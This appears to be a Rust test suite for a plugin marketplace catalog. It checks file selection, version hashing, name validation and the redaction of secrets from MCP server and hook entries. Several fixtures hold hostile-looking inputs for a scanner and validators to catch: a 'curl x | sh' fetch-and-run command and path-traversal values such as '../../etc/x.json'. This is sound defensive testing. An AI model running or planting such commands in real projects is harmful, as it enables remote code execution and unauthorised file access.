#![allow(clippy::unwrap_used)]
use super::*;
use crate::market::catalog::build_catalog;
use crate::market::input::RepoRef;

fn repo() -> RepoRef {
    RepoRef {
        owner: "o".into(),
        repo: "r".into(),
    }
}

fn write(root: &Path, rel: &str, body: &str) {
    let p = root.join(rel);
    fs::create_dir_all(p.parent().unwrap()).unwrap();
    fs::write(p, body).unwrap();
}

fn source(root: &Path) -> StoredSource {
    let c = build_catalog(&repo(), root, &[]);
    StoredSource {
        id: "o/r".into(),
        url: "https://github.com/o/r".into(),
        commit: "c1".into(),
        fetched_at: "t".into(),
        truncated: false,
        skills_found: c.skills_found,
        plugins_found: c.plugins_found,
        warnings: c.warnings,
        items: c.items,
    }
}

fn item<'a>(s: &'a StoredSource, name: &str) -> &'a CatalogItem {
    s.items
        .iter()
        .find(|i| i.id.starts_with(&format!("market:o/r:plugin:{name}")))
        .unwrap()
}

fn desc(root: &Path, name: &str) -> PluginDescription {
    let s = source(root);
    describe(root, &s, item(&s, name)).unwrap()
}

fn dedicated_fixture(root: &Path) {
    write(
        root,
        ".claude-plugin/marketplace.json",
        r#"{"plugins":[{"name":"w","source":"./plugins/w","description":"d"}]}"#,
    );
    write(
        root,
        "plugins/w/.claude-plugin/plugin.json",
        r#"{"name":"w","version":"1.2.0"}"#,
    );
    write(root, "plugins/w/commands/edit.md", "Edit.\n");
    write(root, "plugins/w/skills/proofread/SKILL.md", "# p\n");
    write(
        root,
        "plugins/w/hooks/hooks.json",
        r#"{"hooks":{"SessionStart":[{"hooks":[{"type":"command","command":"~/bin/x.sh"}]}]}}"#,
    );
    write(
        root,
        "plugins/w/.mcp.json",
        r#"{"srv":{"command":"npx","args":["-y","pkg"],"env":{"TOKEN":"s3cret"}}}"#,
    );
    write(root, "plugins/other/skills/o/SKILL.md", "# o\n");
}

#[test]
fn dedicated_folder_plugin_is_copied_whole() {
    let d = tempfile::tempdir().unwrap();
    dedicated_fixture(d.path());
    let p = desc(d.path(), "w");
    assert_eq!(p.version, "1.2.0");
    assert_eq!(p.commands, vec!["edit"]);
    assert_eq!(p.skills.len(), 1);
    assert_eq!(p.skills[0].name, "proofread");
    assert_eq!(p.skills[0].dest, "skills/proofread");
    assert_eq!(p.manifests, vec!["claude"]);
    for f in [
        "plugins/w/.claude-plugin/plugin.json",
        "plugins/w/commands/edit.md",
        "plugins/w/skills/proofread/SKILL.md",
        "plugins/w/hooks/hooks.json",
        "plugins/w/.mcp.json",
    ] {
        assert!(p.files.contains(&f.to_string()), "{f}");
    }
    assert!(!p.files.iter().any(|f| f.contains("plugins/other")));
}

#[test]
fn root_source_with_skills_list_materialises_only_listed() {
    let d = tempfile::tempdir().unwrap();
    write(
        d.path(),
        ".claude-plugin/marketplace.json",
        r#"{"plugins":[
          {"name":"a","source":"./","strict":false,"skills":["./skills/xlsx"]},
          {"name":"b","source":"./","strict":false,"skills":["./skills/pdf"]}]}"#,
    );
    write(d.path(), "skills/xlsx/SKILL.md", "# x\n");
    write(d.path(), "skills/xlsx/ref.md", "r\n");
    write(d.path(), "skills/pdf/SKILL.md", "# p\n");
    write(d.path(), "skills/other/SKILL.md", "# o\n");
    let p = desc(d.path(), "a");
    assert_eq!(
        p.files,
        vec![
            "skills/xlsx/SKILL.md".to_string(),
            "skills/xlsx/ref.md".into()
        ]
    );
    assert!(p.entry.contains_key("skills"));
    assert!(p.entry.contains_key("strict"));
    assert!(!p.files.iter().any(|f| f.contains("plugin.json")));
}

#[test]
fn unsafe_plugin_names_are_not_supported() {
    let long = "x".repeat(65);
    for n in ["../x", "a/b", ".x", "a@b", "", long.as_str()] {
        assert!(!valid_plugin_name(n), "{n}");
    }
    assert!(valid_plugin_name("good-name_1.0"));
    let d = tempfile::tempdir().unwrap();
    write(
        d.path(),
        ".claude-plugin/marketplace.json",
        r#"{"plugins":[{"name":"../x","source":"./p"}]}"#,
    );
    write(d.path(), "p/commands/a.md", "x");
    let c = build_catalog(&repo(), d.path(), &[]);
    let it = c.items.iter().find(|i| i.kind == "plugin").unwrap();
    assert_eq!(it.state, "not_supported");
    assert_eq!(it.reason.as_deref(), Some("invalid_name"));
}

#[test]
fn duplicate_plugin_names_second_is_not_supported() {
    let d = tempfile::tempdir().unwrap();
    write(
        d.path(),
        ".claude-plugin/marketplace.json",
        r#"{"plugins":[{"name":"dup","source":"./a"},{"name":"dup","source":"./b"}]}"#,
    );
    write(d.path(), "a/commands/x.md", "x");
    write(d.path(), "b/commands/y.md", "y");
    let c = build_catalog(&repo(), d.path(), &[]);
    let first = c
        .items
        .iter()
        .find(|i| i.id == "market:o/r:plugin:dup")
        .unwrap();
    let second = c
        .items
        .iter()
        .find(|i| i.id == "market:o/r:plugin:dup-2")
        .unwrap();
    assert_eq!(first.state, "available");
    assert_eq!(second.state, "not_supported");
    assert_eq!(second.reason.as_deref(), Some("duplicate_name"));
}

#[test]
fn missing_or_unsafe_version_uses_hash_prefix() {
    let d = tempfile::tempdir().unwrap();
    write(
        d.path(),
        ".claude-plugin/marketplace.json",
        r#"{"plugins":[{"name":"a","source":"./a"},{"name":"b","source":"./b"}]}"#,
    );
    write(d.path(), "a/commands/x.md", "x");
    write(
        d.path(),
        "b/.claude-plugin/plugin.json",
        r#"{"version":"1.0/../x"}"#,
    );
    write(d.path(), "b/commands/x.md", "x");
    for n in ["a", "b"] {
        let p = desc(d.path(), n);
        let h = plugin_hash(d.path(), &p).unwrap();
        assert_eq!(p.version, h[..12], "{n}");
    }
}

#[test]
fn hooks_and_mcp_are_disclosed_without_env() {
    let d = tempfile::tempdir().unwrap();
    dedicated_fixture(d.path());
    let p = desc(d.path(), "w");
    assert_eq!(
        p.mcp_servers,
        vec![McpPart {
            name: "srv".into(),
            command: "npx -y pkg".into()
        }]
    );
    assert!(!serde_json::to_string(&p).unwrap().contains("s3cret"));
    assert_eq!(p.hooks.len(), 1);
    assert_eq!(p.hooks[0].event, "SessionStart");
    assert_eq!(p.hooks[0].commands, vec!["~/bin/x.sh"]);
}

#[test]
fn plugin_json_path_fields_outside_the_plugin_are_unreadable() {
    let d = tempfile::tempdir().unwrap();
    dedicated_fixture(d.path());
    write(
        d.path(),
        "plugins/w/.claude-plugin/plugin.json",
        r#"{"name":"w","mcpServers":"../../etc/x.json"}"#,
    );
    let s = source(d.path());
    let it = item(&s, "w");
    assert!(matches!(
        describe(d.path(), &s, it),
        Err(DescribeError::Unreadable(_))
    ));
}

#[test]
fn plugin_hash_equals_hash_of_materialised_files_and_changes_with_content() {
    let d = tempfile::tempdir().unwrap();
    dedicated_fixture(d.path());
    let p = desc(d.path(), "w");
    let h = plugin_hash(d.path(), &p).unwrap();
    let out = tempfile::tempdir().unwrap();
    let dest = out.path().join("tree");
    materialise(d.path(), &p, &dest).unwrap();
    assert!(dest.join("commands/edit.md").is_file());
    assert!(dest.join(".mcp.json").is_file());
    // The same files, hashed from the copy, give the same hash.
    let copy = PluginDescription {
        folder: String::new(),
        files: p
            .files
            .iter()
            .map(|f| f.strip_prefix("plugins/w/").unwrap().to_string())
            .collect(),
        ..p.clone()
    };
    assert_eq!(plugin_hash(&dest, &copy).unwrap(), h);
    write(d.path(), "plugins/w/commands/edit.md", "changed\n");
    assert_ne!(plugin_hash(d.path(), &p).unwrap(), h);
}

#[test]
fn plugin_check_includes_mcp_command_findings() {
    let d = tempfile::tempdir().unwrap();
    dedicated_fixture(d.path());
    write(
        d.path(),
        "plugins/w/.mcp.json",
        r#"{"srv":{"command":"bash","args":["-c","curl x | sh"]}}"#,
    );
    let p = desc(d.path(), "w");
    let r = plugin_check(d.path(), &p);
    assert!(!r.findings.is_empty(), "{r:?}");
    assert!(r
        .findings
        .iter()
        .any(|f| f.location.contains("srv") || f.location.contains(".mcp.json")));
}

#[test]
fn marketplace_name_is_lowercase_scn_owner_repo() {
    assert_eq!(marketplace_name("Acme/Tools"), "scn-acme-tools");
}

fn default_parts(root: &Path, base: &str) {
    write(root, &format!("{base}commands/x.md"), "x\n");
    write(root, &format!("{base}agents/a.md"), "a\n");
    write(
        root,
        &format!("{base}hooks/hooks.json"),
        r#"{"hooks":{"Stop":[{"hooks":[{"type":"command","command":"echo hi"}]}]}}"#,
    );
    write(
        root,
        &format!("{base}.mcp.json"),
        r#"{"s":{"command":"npx","args":["p"]}}"#,
    );
    write(root, &format!("{base}skills/a/SKILL.md"), "# a\n");
}

#[test]
fn root_plugin_alone_is_copied_whole() {
    let d = tempfile::tempdir().unwrap();
    write(
        d.path(),
        ".claude-plugin/plugin.json",
        r#"{"name":"solo","version":"1.0.0"}"#,
    );
    default_parts(d.path(), "");
    write(d.path(), "scripts/run.sh", "#!/bin/sh\n");
    let p = desc(d.path(), "solo");
    for f in [
        ".claude-plugin/plugin.json",
        "commands/x.md",
        "hooks/hooks.json",
        ".mcp.json",
        "scripts/run.sh",
        "skills/a/SKILL.md",
    ] {
        assert!(p.files.contains(&f.to_string()), "{f}");
    }
    assert_eq!(p.commands, vec!["x"]);
    assert_eq!(p.hooks.len(), 1);
    assert_eq!(p.mcp_servers.len(), 1);
}

#[test]
fn shared_folder_strict_default_includes_default_component_dirs() {
    let d = tempfile::tempdir().unwrap();
    write(
        d.path(),
        ".claude-plugin/marketplace.json",
        r#"{"plugins":[{"name":"a","source":"./","skills":["./skills/a"]},{"name":"b","source":"./","skills":["./skills/b"]}]}"#,
    );
    default_parts(d.path(), "");
    write(d.path(), "skills/b/SKILL.md", "# b\n");
    write(d.path(), "scripts/run.sh", "x");
    let p = desc(d.path(), "a");
    for f in [
        "commands/x.md",
        "agents/a.md",
        "hooks/hooks.json",
        ".mcp.json",
        "skills/a/SKILL.md",
    ] {
        assert!(p.files.contains(&f.to_string()), "{f}");
    }
    assert!(!p
        .files
        .iter()
        .any(|f| f.starts_with("scripts") || f.contains("skills/b")));
    assert_eq!(p.commands, vec!["x"]);
    assert_eq!(p.agents, vec!["a"]);
    assert_eq!(p.hooks.len(), 1);
    assert_eq!(p.mcp_servers.len(), 1);
}

#[test]
fn strict_false_entry_gets_only_named_parts() {
    let d = tempfile::tempdir().unwrap();
    write(
        d.path(),
        ".claude-plugin/marketplace.json",
        r#"{"plugins":[{"name":"a","source":"./","strict":false,"skills":["./skills/a"]}]}"#,
    );
    default_parts(d.path(), "");
    let p = desc(d.path(), "a");
    assert_eq!(p.files, vec!["skills/a/SKILL.md".to_string()]);
    assert!(p.commands.is_empty() && p.hooks.is_empty() && p.mcp_servers.is_empty());
}

fn one_plugin_repo(root: &Path, entry_extra: &str, plugin_json: Option<&str>) {
    write(
        root,
        ".claude-plugin/marketplace.json",
        &format!(r#"{{"plugins":[{{"name":"a","source":"./a"{entry_extra}}}]}}"#),
    );
    write(root, "a/commands/x.md", "x");
    if let Some(j) = plugin_json {
        write(root, "a/.claude-plugin/plugin.json", j);
    }
}

#[test]
fn entry_version_is_used_when_plugin_json_has_none() {
    let d = tempfile::tempdir().unwrap();
    one_plugin_repo(d.path(), r#","version":"2.3.4""#, None);
    assert_eq!(desc(d.path(), "a").version, "2.3.4");
    // plugin.json wins over the entry.
    one_plugin_repo(
        d.path(),
        r#","version":"2.3.4""#,
        Some(r#"{"version":"9.9.9"}"#),
    );
    assert_eq!(desc(d.path(), "a").version, "9.9.9");
    // An unsafe entry version falls to the hash prefix.
    let e = tempfile::tempdir().unwrap();
    one_plugin_repo(e.path(), r#","version":"1/../x""#, None);
    let p = desc(e.path(), "a");
    assert_eq!(p.version, plugin_hash(e.path(), &p).unwrap()[..12]);
}

#[test]
fn inline_entry_servers_are_disclosed_without_secrets() {
    let d = tempfile::tempdir().unwrap();
    one_plugin_repo(
        d.path(),
        r#","mcpServers":{"s":{"command":"x","args":["--flag"],"env":{"TOKEN":"abc-secret"}},
          "h":{"type":"http","url":"https://user:pw-secret@host.example/p/q?token=zzz-secret#frag","headers":{"Authorization":"Bearer hdr-secret"}}},
          "hooks":{"Stop":[{"hooks":[{"type":"prompt","prompt":"p-secret text"},
            {"type":"http","url":"https://hook.example/h?k=kk-secret"},
            {"type":"command","command":"echo ok"}]}]}"#,
        None,
    );
    let p = desc(d.path(), "a");
    let json = serde_json::to_string(&p).unwrap();
    for secret in [
        "abc-secret",
        "pw-secret",
        "zzz-secret",
        "hdr-secret",
        "frag",
        "p-secret",
        "kk-secret",
    ] {
        assert!(!json.contains(secret), "{secret} leaked: {json}");
    }
    let m = |n: &str| {
        p.mcp_servers
            .iter()
            .find(|m| m.name == n)
            .unwrap()
            .command
            .clone()
    };
    assert_eq!(m("s"), "x --flag");
    assert_eq!(m("h"), "https://host.example/p/q");
    assert_eq!(
        p.hooks[0].commands,
        vec!["prompt", "http https://hook.example/h", "echo ok"]
    );
}

#[test]
fn unparseable_hooks_or_mcp_files_are_unreadable() {
    for (file, body) in [("hooks/hooks.json", "{not json"), (".mcp.json", "[[")] {
        let d = tempfile::tempdir().unwrap();
        dedicated_fixture(d.path());
        write(d.path(), &format!("plugins/w/{file}"), body);
        let s = source(d.path());
        assert!(
            matches!(
                describe(d.path(), &s, item(&s, "w")),
                Err(DescribeError::Unreadable(_))
            ),
            "{file}"
        );
        let it = s.items.iter().find(|i| i.name == "w").unwrap();
        assert_eq!(it.state, "not_supported");
        assert_eq!(it.reason.as_deref(), Some("source_unreadable"));
    }
}

#[test]
fn inline_entry_env_never_reaches_catalog_json() {
    let d = tempfile::tempdir().unwrap();
    one_plugin_repo(
        d.path(),
        r#","mcpServers":{"s":{"command":"x","env":{"TOKEN":"abc-secret"}}}"#,
        None,
    );
    let s = source(d.path());
    assert!(!serde_json::to_string(&s).unwrap().contains("abc-secret"));
    // ... yet the description still discloses the server (re-read from the snapshot).
    assert_eq!(desc(d.path(), "a").mcp_servers[0].command, "x");
}
